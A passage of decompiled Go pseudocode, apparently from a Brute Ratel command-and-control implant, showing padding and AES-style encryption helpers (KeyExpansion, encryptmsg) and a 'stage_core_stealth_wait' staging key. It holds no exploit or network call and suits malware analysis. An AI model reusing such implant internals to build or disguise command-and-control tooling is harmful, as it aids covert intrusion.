    v291 = runtime.gcWriteBarrier2();
    *v291 = v290;
    v291[1] = *v286;
  }
  *v286 = v290;
  v292 = qword_B228C8 + v324;
  if ( v334 < qword_B228C8 + v324 )
    runtime.panicSliceAcap(v324, v287, v292);
  if ( v292 < v324 )
    runtime.panicSliceB(v324, v287);
  v334 = qword_B228C8;
  v293 = (_QWORD *)runtime.mapaccess1_faststr(
                     &`RTYPE_map[string]map[string][]uint8`,
                     qword_B59158,
                     "stage_core_stealth_wait",
                     23);
  result = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, *v293, &unk_84C120, 3);
  result[1] = (void *)v334;
  result[2] = (void *)(v377._2 - v324 - 16);
  v295 = &v340[((__int64)(16 - (v377._2 - v324)) >> 63) & v324];
  if ( dword_B89DB0 != 0 )
  {
    v296 = runtime.gcWriteBarrier2();
    *v296 = v295;
    v296[1] = *result;
  }
  *result = v295;
  return result;
}


/* ---- main.main.func7.1  @ ./brute_ratel.go:1892  ---- */
// main.main.func7.1
_3__QWORDs __golang main.main.func7.1(
        __int64 a1,
        unsigned __int64 a2,
        __int64 a3,
        __int64 a4,
        unsigned __int64 a5,
        __int64 a6)
{
  __int64 v6; // r14
  __int64 v7; // rax
  __int64 v8; // rdx
  __int64 v9; // r9
  unsigned __int64 v10; // r10
  unsigned __int64 v11; // rbx
  unsigned __int64 v12; // rsi
  _BYTE v16[184]; // [rsp+60h] [rbp-B8h] BYREF
  __int64 v17; // [rsp+120h] [rbp+8h]
  __int64 v18; // [rsp+120h] [rbp+8h]
  unsigned __int64 v19; // [rsp+128h] [rbp+10h]
  unsigned __int64 v20; // [rsp+128h] [rbp+10h]
  __int64 v21; // [rsp+130h] [rbp+18h]
  __int64 v22; // [rsp+130h] [rbp+18h]
  __int64 v23; // [rsp+138h] [rbp+20h]
  unsigned __int64 v24; // [rsp+140h] [rbp+28h]
  unsigned __int64 v25; // [rsp+140h] [rbp+28h]
  __int64 v26; // [rsp+148h] [rbp+30h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v16[48] <= *(_QWORD *)(v6 + 16) )
  {
    v18 = a1;
    v20 = a2;
    v22 = a3;
    v23 = a4;
    v25 = a5;
    v26 = a6;
    runtime.morestack_noctxt(a1);
    a1 = v18;
    a2 = v20;
    a3 = v22;
    a4 = v23;
    a5 = v25;
    a6 = v26;
  }
  if ( (a2 & 0xF) != 0 )
  {
    result._0 = 0;
    result._1 = 0;
    result._2 = 0;
  }
  else
  {
    v19 = a2;
    v17 = a1;
    v24 = a5;
    v21 = a3;
    v7 = a4;
    memset(v16, 0, 176);
    main.KeyExpansion(v7, a5, a6, (__int64)v16, 0xB0u, 176);
    v8 = v21;
    v9 = v17;
    v10 = v19;
    v11 = v24;
    v12 = 0;
    while ( (__int64)v10 > (__int64)v12 )
    {
      if ( v10 < v12 )
        runtime.panicSliceB(v12, v11);
      v12 += 16LL;
      v8 = v21;
      v11 = v24;
      v9 = v17;
      v10 = v19;
    }
    result._0 = v9;
    result._1 = v10;
    result._2 = v8;
  }
  return result;
}


/* ---- main.main.func7.2  @ ./brute_ratel.go:1925  ---- */
// main.main.func7.2
_3__QWORDs __golang main.main.func7.2(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4, unsigned __int64 a5)
{
  __int64 v5; // r14
  __int64 v6; // rax
  unsigned __int64 v7; // rbx
  __int64 v8; // rdx
  unsigned __int64 v9; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v14; // r9
  bool v15; // cc
  unsigned __int64 v16; // rbx
  __int64 v17; // rdx
  __int64 v18; // r9
  unsigned __int64 v19; // r10
  unsigned __int64 v20; // rax
  __int64 v21; // [rsp+58h] [rbp-E8h]
  unsigned __int64 v22; // [rsp+60h] [rbp-E0h]
  _BYTE v23[176]; // [rsp+70h] [rbp-D0h] BYREF
  __int64 v24; // [rsp+120h] [rbp-20h]
  __int128 v25; // [rsp+128h] [rbp-18h]
  __int64 v26; // [rsp+148h] [rbp+8h]
  __int64 v27; // [rsp+148h] [rbp+8h]
  unsigned __int64 v28; // [rsp+150h] [rbp+10h]
  unsigned __int64 v29; // [rsp+150h] [rbp+10h]
  __int64 v30; // [rsp+158h] [rbp+18h]
  __int64 v31; // [rsp+158h] [rbp+18h]
  __int64 v32; // [rsp+160h] [rbp+20h]
  __int64 v33; // [rsp+160h] [rbp+20h]
  unsigned __int64 v34; // [rsp+168h] [rbp+28h]
  unsigned __int64 v35; // [rsp+168h] [rbp+28h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v23[32] <= *(_QWORD *)(v5 + 16) )
  {
    v27 = a1;
    v29 = a2;
    v31 = a3;
    v33 = a4;
    v35 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v27;
    a2 = v29;
    a3 = v31;
    a4 = v33;
    a5 = v35;
  }
  v24 = 0;
  v25 = 0;
  v21 = a5;
  if ( (a2 & 0xF) != 0 )
  {
    result._0 = 0;
    result._1 = 0;
    result._2 = 0;
  }
  else
  {
    v26 = a1;
    v34 = a5;
    v32 = a4;
    v30 = a3;
    v28 = a2;
    if ( (a5 & 0xF) != 0 )
      v21 = 16 * ((a5 >> 4) + 1);
    v6 = runtime.makeslice(&RTYPE_uint8, v21, v21);
    *(_QWORD *)&v25 = v21;
    *((_QWORD *)&v25 + 1) = v21;
    v24 = v6;
    v8 = v32;
    v9 = v34;
    for ( i = 0; (__int64)v9 > (__int64)i; i = v14 )
    {
      if ( *(unsigned __int8 *)(v8 + i) >= 0x80u )
      {
        v22 = i;
        v7 = runtime.decoderune(v8, v9, i)._1;
        i = v22;
        v15 = v34 <= v22;
        v8 = v32;
        v9 = v34;
        v14 = v7;
      }
      else
      {
        v14 = i + 1;
        v15 = v9 <= i;
      }
      if ( v15 )
        runtime.panicIndex(i, v7, v9);
      if ( i >= (unsigned __int64)v25 )
        runtime.panicIndex(i, v7, v25);
      *(_BYTE *)(v24 + i) = *(_BYTE *)(v8 + i);
    }
    memset(v23, 0, sizeof(v23));
    main.KeyExpansion(v24, v25, *((__int64 *)&v25 + 1), (__int64)v23, 0xB0u, 176);
    v17 = v30;
    v18 = v26;
    v19 = v28;
    v20 = 0;
    while ( (__int64)v19 > (__int64)v20 )
    {
      if ( v19 < v20 )
        runtime.panicSliceB(v20, v16);
      v20 += 16LL;
      v16 = v28;
      v17 = v30;
      v18 = v26;
      v19 = v28;
    }
    result._0 = v18;
    result._1 = v19;
    result._2 = v17;
  }
  return result;
}


/* ---- main.main.func7.3  @ ./brute_ratel.go:1948  ---- */
// main.main.func7.3
_3__QWORDs __golang main.main.func7.3(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4)
{
  __int64 v4; // r14
  __int64 v5; // rax
  unsigned __int64 v6; // rbx
  __int64 v7; // rdx
  unsigned __int64 v8; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v10; // rdi
  bool v11; // cc
  __int64 v12; // rax
  unsigned __int64 v13; // rbx
  __int64 v14; // rdx
  unsigned __int64 v15; // rsi
  unsigned __int64 j; // rax
  unsigned __int64 v17; // r9
  bool v18; // cc
  __int64 v19; // rbx
  unsigned __int64 k; // rax
  __int64 v24; // [rsp+58h] [rbp-110h]
  __int64 v25; // [rsp+60h] [rbp-108h]
  unsigned __int64 v26; // [rsp+68h] [rbp-100h]
  unsigned __int64 v27; // [rsp+70h] [rbp-F8h]
  unsigned __int64 v28; // [rsp+78h] [rbp-F0h]
  _BYTE v29[176]; // [rsp+80h] [rbp-E8h] BYREF
  __int64 v30; // [rsp+130h] [rbp-38h]
  __int128 v31; // [rsp+138h] [rbp-30h]
  __int64 v32; // [rsp+148h] [rbp-20h]
  __int128 v33; // [rsp+150h] [rbp-18h]
  __int64 v34; // [rsp+170h] [rbp+8h]
  __int64 v35; // [rsp+170h] [rbp+8h]
  unsigned __int64 v36; // [rsp+178h] [rbp+10h]
  unsigned __int64 v37; // [rsp+178h] [rbp+10h]
  __int64 v38; // [rsp+180h] [rbp+18h]
  __int64 v39; // [rsp+180h] [rbp+18h]
  unsigned __int64 v40; // [rsp+188h] [rbp+20h]
  __int64 v41; // [rsp+188h] [rbp+20h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v29[16] <= *(_QWORD *)(v4 + 16) )
  {
    v35 = a1;
    v37 = a2;
    v39 = a3;
    v41 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v35;
    a2 = v37;
    a3 = v39;
    a4 = v41;
  }
  v40 = a4;
  v38 = a3;
  v36 = a2;
  v34 = a1;
  v30 = 0;
  v31 = 0;
  v32 = 0;
  v33 = 0;
  v24 = a2;
  v25 = a4;
  if ( (a2 & 0xF) != 0 )
    v24 = 16 * ((a2 >> 4) + 1);
  v5 = runtime.makeslice(&RTYPE_uint8, v24, v24);
  *(_QWORD *)&v31 = v24;
  *((_QWORD *)&v31 + 1) = v24;
  v30 = v5;
  v7 = v34;
  v8 = v36;
  for ( i = 0; (__int64)v8 > (__int64)i; i = v10 )
  {
    if ( *(unsigned __int8 *)(v7 + i) >= 0x80u )
    {
      v27 = i;
      v6 = runtime.decoderune(v7, v8, i)._1;
      i = v27;
      v11 = v36 <= v27;
      v7 = v34;
      v8 = v36;
      v10 = v6;
    }
    else
    {
      v10 = i + 1;
      v11 = v8 <= i;
    }
    if ( v11 )
      runtime.panicIndex(i, v6, v8);
    if ( i >= (unsigned __int64)v31 )
      runtime.panicIndex(i, v6, v31);
    *(_BYTE *)(v30 + i) = *(_BYTE *)(v7 + i);
  }
  if ( (v25 & 0xF) != 0 )
    v25 = 16 * (v25 / 16 + 1);
  v12 = runtime.makeslice(&RTYPE_uint8, v25, v25);
  *(_QWORD *)&v33 = v25;
  *((_QWORD *)&v33 + 1) = v25;
  v32 = v12;
  v14 = v38;
  v15 = v40;
  for ( j = 0; (__int64)v15 > (__int64)j; j = v17 )
  {
    if ( *(unsigned __int8 *)(v14 + j) >= 0x80u )
    {
      v26 = j;
      v13 = runtime.decoderune(v14, v15, j)._1;
      j = v26;
      v18 = v40 <= v26;
      v14 = v38;
      v15 = v40;
      v17 = v13;
    }
    else
    {
      v17 = j + 1;
      v18 = v15 <= j;
    }
    if ( v18 )
      runtime.panicIndex(j, v13, v15);
    if ( j >= (unsigned __int64)v33 )
      runtime.panicIndex(j, v13, v33);
    *(_BYTE *)(v32 + j) = *(_BYTE *)(v14 + j);
  }
  memset(v29, 0, sizeof(v29));
  main.KeyExpansion(v32, v33, *((__int64 *)&v33 + 1), (__int64)v29, 0xB0u, 176);
  for ( k = 0; v24 > (__int64)k; k = v28 + 16 )
  {
    if ( k > (unsigned __int64)v31 )
      runtime.panicSliceB(k, v19);
    v28 = k;
    main.encryptmsg(
      (k & ((__int64)(k - *((_QWORD *)&v31 + 1)) >> 63)) + v30,
      v31 - k,
      *((_QWORD *)&v31 + 1) - k,
      v32,
      v33,
      *((__int64 *)&v33 + 1),
      (__int64)v29,
      0xB0u,
      176);
  }
  result._0 = v30;
  result._2 = *((_QWORD *)&v31 + 1);
  result._1 = v31;
  return result;
}


/* ---- main.main.func7.4  @ ./brute_ratel.go:1973  ---- */
// main.main.func7.4
_3__QWORDs __golang main.main.func7.4(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4)
{
  __int64 v4; // r14
  __int64 v5; // rax
  unsigned __int64 v6; // rbx
  __int64 v7; // rdx
  unsigned __int64 v8; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v10; // rdi
  bool v11; // cc
  __int64 v12; // rax
  unsigned __int64 v13; // rbx
  __int64 v14; // rdx
  unsigned __int64 v15; // rsi
  unsigned __int64 j; // rax
  unsigned __int64 v17; // r9
  bool v18; // cc
  __int64 v19; // rbx
  unsigned __int64 k; // rax
  __int64 v24; // [rsp+58h] [rbp-110h]
  __int64 v25; // [rsp+60h] [rbp-108h]
  unsigned __int64 v26; // [rsp+68h] [rbp-100h]
  unsigned __int64 v27; // [rsp+70h] [rbp-F8h]
  unsigned __int64 v28; // [rsp+78h] [rbp-F0h]
  _BYTE v29[176]; // [rsp+80h] [rbp-E8h] BYREF
  __int64 v30; // [rsp+130h] [rbp-38h]
  __int128 v31; // [rsp+138h] [rbp-30h]
  __int64 v32; // [rsp+148h] [rbp-20h]
  __int128 v33; // [rsp+150h] [rbp-18h]
  __int64 v34; // [rsp+170h] [rbp+8h]
  __int64 v35; // [rsp+170h] [rbp+8h]
  unsigned __int64 v36; // [rsp+178h] [rbp+10h]
  unsigned __int64 v37; // [rsp+178h] [rbp+10h]
  __int64 v38; // [rsp+180h] [rbp+18h]
  __int64 v39; // [rsp+180h] [rbp+18h]
  unsigned __int64 v40; // [rsp+188h] [rbp+20h]
  __int64 v41; // [rsp+188h] [rbp+20h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v29[16] <= *(_QWORD *)(v4 + 16) )
  {
    v35 = a1;
    v37 = a2;
    v39 = a3;
    v41 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v35;
    a2 = v37;
    a3 = v39;
    a4 = v41;
  }
  v40 = a4;
  v38 = a3;
  v36 = a2;
  v34 = a1;
  v30 = 0;
  v31 = 0;
  v32 = 0;
  v33 = 0;
  v24 = a2;
  v25 = a4;
  if ( (a2 & 0xF) != 0 )
    v24 = 16 * ((a2 >> 4) + 1);
  v5 = runtime.makeslice(&RTYPE_uint8, v24, v24);
  *(_QWORD *)&v31 = v24;
  *((_QWORD *)&v31 + 1) = v24;
  v30 = v5;
  v7 = v34;
  v8 = v36;
  for ( i = 0; (__int64)v8 > (__int64)i; i = v10 )
  {
    if ( *(unsigned __int8 *)(v7 + i) >= 0x80u )
    {
      v27 = i;
      v6 = runtime.decoderune(v7, v8, i)._1;
      i = v27;
      v11 = v36 <= v27;
      v7 = v34;
      v8 = v36;
      v10 = v6;
    }
    else
    {
      v10 = i + 1;
      v11 = v8 <= i;
    }
    if ( v11 )
      runtime.panicIndex(i, v6, v8);
    if ( i >= (unsigned __int64)v31 )
      runtime.panicIndex(i, v6, v31);
    *(_BYTE *)(v30 + i) = *(_BYTE *)(v7 + i);
  }
  if ( (v25 & 0xF) != 0 )
    v25 = 16 * (v25 / 16 + 1);
  v12 = runtime.makeslice(&RTYPE_uint8, v25, v25);
  *(_QWORD *)&v33 = v25;
  *((_QWORD *)&v33 + 1) = v25;
  v32 = v12;
  v14 = v38;
  v15 = v40;
  for ( j = 0; (__int64)v15 > (__int64)j; j = v17 )
  {
    if ( *(unsigned __int8 *)(v14 + j) >= 0x80u )
    {
      v26 = j;
      v13 = runtime.decoderune(v14, v15, j)._1;
      j = v26;
      v18 = v40 <= v26;
      v14 = v38;
      v15 = v40;
      v17 = v13;
    }
    else
    {
      v17 = j + 1;
      v18 = v15 <= j;
    }
    if ( v18 )
      runtime.panicIndex(j, v13, v15);
    if ( j >= (unsigned __int64)v33 )
      runtime.panicIndex(j, v13, v33);
    *(_BYTE *)(v32 + j) = *(_BYTE *)(v14 + j);
  }
  memset(v29, 0, sizeof(v29));
  main.KeyExpansion(v32, v33, *((__int64 *)&v33 + 1), (__int64)v29, 0xB0u, 176);
  for ( k = 0; v24 > (__int64)k; k = v28 + 16 )
  {
    if ( k > (unsigned __int64)v31 )
      runtime.panicSliceB(k, v19);
    v28 = k;
    main.encryptmsg(
      (k & ((__int64)(k - *((_QWORD *)&v31 + 1)) >> 63)) + v30,
      v31 - k,
      *((_QWORD *)&v31 + 1) - k,
      v32,
      v33,
      *((__int64 *)&v33 + 1),
      (__int64)v29,
      0xB0u,
      176);
  }
  result._0 = v30;
  result._2 = *((_QWORD *)&v31 + 1);
  result._1 = v31;
  return result;
}


/* ---- main.main.func7.5  @ ./brute_ratel.go:2002  ---- */
// main.main.func7.5
_3__QWORDs __golang main.main.func7.5(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4)
{
  __int64 v4; // r14
  __int64 v5; // rax
  unsigned __int64 v6; // rbx
  __int64 v7; // rdx
  unsigned __int64 v8; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v10; // rdi
  bool v11; // cc
  __int64 v12; // rax
  unsigned __int64 v13; // rbx
  __int64 v14; // rdx
  unsigned __int64 v15; // rsi
  unsigned __int64 j; // rax
  unsigned __int64 v17; // r9
  bool v18; // cc
  __int64 v19; // rbx
  unsigned __int64 k; // rax
  __int64 v24; // [rsp+58h] [rbp-110h]
  __int64 v25; // [rsp+60h] [rbp-108h]
  unsigned __int64 v26; // [rsp+68h] [rbp-100h]
  unsigned __int64 v27; // [rsp+70h] [rbp-F8h]
  unsigned __int64 v28; // [rsp+78h] [rbp-F0h]
  _BYTE v29[176]; // [rsp+80h] [rbp-E8h] BYREF
  __int64 v30; // [rsp+130h] [rbp-38h]
  __int128 v31; // [rsp+138h] [rbp-30h]
  __int64 v32; // [rsp+148h] [rbp-20h]
  __int128 v33; // [rsp+150h] [rbp-18h]
  __int64 v34; // [rsp+170h] [rbp+8h]
  __int64 v35; // [rsp+170h] [rbp+8h]
  unsigned __int64 v36; // [rsp+178h] [rbp+10h]
  unsigned __int64 v37; // [rsp+178h] [rbp+10h]
  __int64 v38; // [rsp+180h] [rbp+18h]
  __int64 v39; // [rsp+180h] [rbp+18h]
  unsigned __int64 v40; // [rsp+188h] [rbp+20h]
  __int64 v41; // [rsp+188h] [rbp+20h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v29[16] <= *(_QWORD *)(v4 + 16) )
  {
    v35 = a1;
    v37 = a2;
    v39 = a3;
    v41 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v35;
    a2 = v37;
    a3 = v39;
    a4 = v41;
  }
  v40 = a4;
  v38 = a3;
  v36 = a2;
  v34 = a1;
  v30 = 0;
  v31 = 0;
  v32 = 0;
  v33 = 0;
  v24 = a2;
  v25 = a4;
  if ( (a2 & 0xF) != 0 )
    v24 = 16 * ((a2 >> 4) + 1);
  v5 = runtime.makeslice(&RTYPE_uint8, v24, v24);
  *(_QWORD *)&v31 = v24;
  *((_QWORD *)&v31 + 1) = v24;
  v30 = v5;
  v7 = v34;
  v8 = v36;
  for ( i = 0; (__int64)v8 > (__int64)i; i = v10 )
  {
    if ( *(unsigned __int8 *)(v7 + i) >= 0x80u )
    {
      v27 = i;
      v6 = runtime.decoderune(v7, v8, i)._1;
      i = v27;
      v11 = v36 <= v27;
      v7 = v34;
      v8 = v36;
      v10 = v6;
    }
    else
    {
      v10 = i + 1;
      v11 = v8 <= i;
    }
    if ( v11 )
      runtime.panicIndex(i, v6, v8);
    if ( i >= (unsigned __int64)v31 )
      runtime.panicIndex(i, v6, v31);
    *(_BYTE *)(v30 + i) = *(_BYTE *)(v7 + i);
  }
  if ( (v25 & 0xF) != 0 )
    v25 = 16 * (v25 / 16 + 1);
  v12 = runtime.makeslice(&RTYPE_uint8, v25, v25);
  *(_QWORD *)&v33 = v25;
  *((_QWORD *)&v33 + 1) = v25;
  v32 = v12;
  v14 = v38;
  v15 = v40;
  for ( j = 0; (__int64)v15 > (__int64)j; j = v17 )
  {
    if ( *(unsigned __int8 *)(v14 + j) >= 0x80u )
    {
      v26 = j;
      v13 = runtime.decoderune(v14, v15, j)._1;
      j = v26;
      v18 = v40 <= v26;
      v14 = v38;
      v15 = v40;
      v17 = v13;
    }
    else
    {
      v17 = j + 1;
      v18 = v15 <= j;
    }
    if ( v18 )
      runtime.panicIndex(j, v13, v15);
    if ( j >= (unsigned __int64)v33 )
      runtime.panicIndex(j, v13, v33);
    *(_BYTE *)(v32 + j) = *(_BYTE *)(v14 + j);
  }
  memset(v29, 0, sizeof(v29));
  main.KeyExpansion(v32, v33, *((__int64 *)&v33 + 1), (__int64)v29, 0xB0u, 176);
  for ( k = 0; v24 > (__int64)k; k = v28 + 16 )
  {
    if ( k > (unsigned __int64)v31 )
      runtime.panicSliceB(k, v19);
    v28 = k;
    main.encryptmsg(
      (k & ((__int64)(k - *((_QWORD *)&v31 + 1)) >> 63)) + v30,
      v31 - k,
      *((_QWORD *)&v31 + 1) - k,
      v32,
      v33,
      *((__int64 *)&v33 + 1),
      (__int64)v29,
      0xB0u,
      176);
  }
  result._0 = v30;
  result._2 = *((_QWORD *)&v31 + 1);
  result._1 = v31;
  return result;
}


/* ---- main.main.func7.6  @ ./brute_ratel.go:2021  ---- */
// main.main.func7.6
_3__QWORDs __golang main.main.func7.6(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4, unsigned __int64 a5)
{
  __int64 v5; // r14
  __int64 v6; // rax
  unsigned __int64 v7; // rbx
  __int64 v8; // rdx
  unsigned __int64 v9; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v14; // r9
  bool v15; // cc
  unsigned __int64 v16; // rbx
  __int64 v17; // rdx
  __int64 v18; // r9
  unsigned __int64 v19; // r10
  unsigned __int64 v20; // rax
  __int64 v21; // [rsp+58h] [rbp-E8h]
  unsigned __int64 v22; // [rsp+60h] [rbp-E0h]
  _BYTE v23[176]; // [rsp+70h] [rbp-D0h] BYREF
  __int64 v24; // [rsp+120h] [rbp-20h]
  __int128 v25; // [rsp+128h] [rbp-18h]
  __int64 v26; // [rsp+148h] [rbp+8h]
  __int64 v27; // [rsp+148h] [rbp+8h]
  unsigned __int64 v28; // [rsp+150h] [rbp+10h]
  unsigned __int64 v29; // [rsp+150h] [rbp+10h]
  __int64 v30; // [rsp+158h] [rbp+18h]
  __int64 v31; // [rsp+158h] [rbp+18h]
  __int64 v32; // [rsp+160h] [rbp+20h]
  __int64 v33; // [rsp+160h] [rbp+20h]
  unsigned __int64 v34; // [rsp+168h] [rbp+28h]
  unsigned __int64 v35; // [rsp+168h] [rbp+28h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v23[32] <= *(_QWORD *)(v5 + 16) )
  {
    v27 = a1;
    v29 = a2;
    v31 = a3;
    v33 = a4;
    v35 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v27;
    a2 = v29;
    a3 = v31;
    a4 = v33;
    a5 = v35;
  }
  v24 = 0;
  v25 = 0;
  v21 = a5;
  if ( (a2 & 0xF) != 0 )
  {
    result._0 = 0;
    result._1 = 0;
    result._2 = 0;
  }
  else
  {
    v26 = a1;
    v34 = a5;
    v32 = a4;
    v30 = a3;
    v28 = a2;
    if ( (a5 & 0xF) != 0 )
      v21 = 16 * ((a5 >> 4) + 1);
    v6 = runtime.makeslice(&RTYPE_uint8, v21, v21);
    *(_QWORD *)&v25 = v21;
    *((_QWORD *)&v25 + 1) = v21;
    v24 = v6;
    v8 = v32;
    v9 = v34;
    for ( i = 0; (__int64)v9 > (__int64)i; i = v14 )
    {
      if ( *(unsigned __int8 *)(v8 + i) >= 0x80u )
      {
        v22 = i;
        v7 = runtime.decoderune(v8, v9, i)._1;
        i = v22;
        v15 = v34 <= v22;
        v8 = v32;
        v9 = v34;
        v14 = v7;
      }
      else
      {
        v14 = i + 1;
        v15 = v9 <= i;
      }
      if ( v15 )
        runtime.panicIndex(i, v7, v9);
      if ( i >= (unsigned __int64)v25 )
        runtime.panicIndex(i, v7, v25);
      *(_BYTE *)(v24 + i) = *(_BYTE *)(v8 + i);
    }
    memset(v23, 0, sizeof(v23));
    main.KeyExpansion(v24, v25, *((__int64 *)&v25 + 1), (__int64)v23, 0xB0u, 176);
    v17 = v30;
    v18 = v26;
    v19 = v28;
    v20 = 0;
    while ( (__int64)v19 > (__int64)v20 )
    {
      if ( v19 < v20 )
        runtime.panicSliceB(v20, v16);
      v20 += 16LL;
      v16 = v28;
      v17 = v30;
      v18 = v26;
      v19 = v28;
    }
    result._0 = v18;
    result._1 = v19;
    result._2 = v17;
  }
  return result;
}

